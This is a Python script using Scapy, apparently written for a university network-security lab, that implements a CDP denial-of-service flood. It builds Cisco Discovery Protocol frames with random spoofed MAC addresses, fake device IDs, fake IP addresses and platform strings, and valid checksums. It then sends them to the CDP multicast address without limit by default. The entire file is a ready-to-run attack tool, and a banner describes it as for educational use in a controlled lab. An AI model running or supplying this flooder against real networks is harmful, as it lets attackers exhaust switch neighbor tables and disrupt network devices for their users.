#!/usr/bin/env python3
"""
CDP DoS Attack - Matricula 2025-0719
"""
import random
import sys
import time
import signal
import struct
import argparse

from scapy.all import Ether, LLC, SNAP, sendp, conf

RED    = "\033[91m"
GREEN  = "\033[92m"
YELLOW = "\033[93m"
CYAN   = "\033[96m"
RESET  = "\033[0m"
BOLD   = "\033[1m"

BANNER = f"""
{RED}{BOLD}
╔══════════════════════════════════════════════════════════════╗
║           CDP DoS ATTACK TOOL  -  Matricula: 2025-0719       ║
║        SOLO PARA USO EDUCATIVO EN LABORATORIO CONTROLADO     ║
╚══════════════════════════════════════════════════════════════╝
{RESET}"""

packets_sent = 0
running = True

def signal_handler(sig, frame):
    global running
    running = False
    print(f"\n{GREEN}[+] Total paquetes enviados: {packets_sent}{RESET}")
    sys.exit(0)

def random_mac():
    return "02:%02x:%02x:%02x:%02x:%02x" % tuple(
        random.randint(0, 255) for _ in range(5)
    )

def checksum(data):
    """Calcula checksum CDP correcto"""
    if len(data) % 2 != 0:
        data += b'\x00'
    s = 0
    for i in range(0, len(data), 2):
        w = (data[i] << 8) + data[i+1]
        s += w
    s = (s >> 16) + (s & 0xffff)
    s += (s >> 16)
    return ~s & 0xffff

def build_cdp_packet(src_mac, device_id):
    """Construye paquete CDP v1 con checksum correcto"""

    # TLV Device ID (type=0x0001)
    dev_id   = device_id.encode()
    tlv_dev  = struct.pack(">HH", 0x0001, 4 + len(dev_id)) + dev_id

    # TLV Addresses (type=0x0002) - IP address falsa
    ip = bytes([random.randint(1,254) for _ in range(4)])
    addr_entry = (
        b'\x01'           # protocol type = NLPID
        b'\x01'           # protocol length
        b'\xcc'           # IP protocol
        + struct.pack(">H", 4)  # address length
        + ip
    )
    tlv_addr = struct.pack(">HHI", 0x0002, 4 + 4 + len(addr_entry), 1) + addr_entry

    # TLV Port ID (type=0x0003)
    port    = f"FastEthernet0/{random.randint(0,24)}".encode()
    tlv_port = struct.pack(">HH", 0x0003, 4 + len(port)) + port

    # TLV Capabilities (type=0x0004)
    tlv_cap = struct.pack(">HHI", 0x0004, 8, 0x00000029)

    # TLV Platform (type=0x0006)
    platform  = random.choice([b"cisco WS-C2960", b"cisco WS-C3560", b"Cisco 2811"])
    tlv_plat  = struct.pack(">HH", 0x0006, 4 + len(platform)) + platform

    # TLV Software Version (type=0x0005)
    version  = b"Cisco IOS Software, Version 12.4"
    tlv_ver  = struct.pack(">HH", 0x0005, 4 + len(version)) + version

    # Construir payload CDP sin checksum
    cdp_no_cksum = (
        b'\x01'        # CDP version 1
        b'\xb4'        # TTL = 180 segundos
        b'\x00\x00'    # checksum placeholder
        + tlv_dev
        + tlv_addr
        + tlv_port
        + tlv_cap
        + tlv_plat
        + tlv_ver
    )

    # Calcular e insertar checksum correcto
    cksum = checksum(cdp_no_cksum)
    cdp_payload = cdp_no_cksum[:2] + struct.pack(">H", cksum) + cdp_no_cksum[4:]

    pkt = (
        Ether(src=src_mac, dst="01:00:0c:cc:cc:cc")
        / LLC(dsap=0xaa, ssap=0xaa, ctrl=0x03)
        / SNAP(OUI=0x00000c, code=0x2000)
        / cdp_payload
    )
    return pkt

def run_attack(iface, count, delay, verbose):
    global packets_sent, running
    conf.verb = 0

    print(f"{CYAN}[*] Interfaz : {iface}{RESET}")
    print(f"{CYAN}[*] Paquetes : {'Infinito' if count == 0 else count}{RESET}")
    print(f"{YELLOW}[*] Iniciando ataque CDP DoS... (Ctrl+C para detener){RESET}\n")

    while running:
        if count != 0 and packets_sent >= count:
            break

        src_mac   = random_mac()
        device_id = f"Cisco-{random.randint(1000,9999)}"

        try:
            pkt = build_cdp_packet(src_mac, device_id)
            sendp(pkt, iface=iface, verbose=False)
            packets_sent += 1

            if verbose:
                print(f"{GREEN}[+]{RESET} Pkt #{packets_sent} | MAC: {src_mac} | ID: {device_id}")
            elif packets_sent % 50 == 0:
                print(f"{GREEN}[+]{RESET} Paquetes CDP enviados: {packets_sent}", end="\r")

            if delay > 0:
                time.sleep(delay)

        except PermissionError:
            print(f"\n{RED}[!] Ejecute como root: sudo python3 {sys.argv[0]}{RESET}")
            sys.exit(1)
        except Exception as e:
            print(f"\n{RED}[!] Error: {e}{RESET}")
            continue

    print(f"\n{GREEN}[+] Completado. Total: {packets_sent}{RESET}")

def parse_args():
    parser = argparse.ArgumentParser(description="CDP DoS - Matricula 2025-0719")
    parser.add_argument("-i", "--iface",   required=True, help="Interfaz (ej: eth1)")
    parser.add_argument("-c", "--count",   type=int, default=0, help="Paquetes (0=infinito)")
    parser.add_argument("-d", "--delay",   type=float, default=0.001, help="Delay en segundos")
    parser.add_argument("-v", "--verbose", action="store_true", help="Modo verbose")
    return parser.parse_args()

if __name__ == "__main__":
    print(BANNER)
    signal.signal(signal.SIGINT, signal_handler)
    args = parse_args()
    run_attack(args.iface, args.count, args.delay, args.verbose)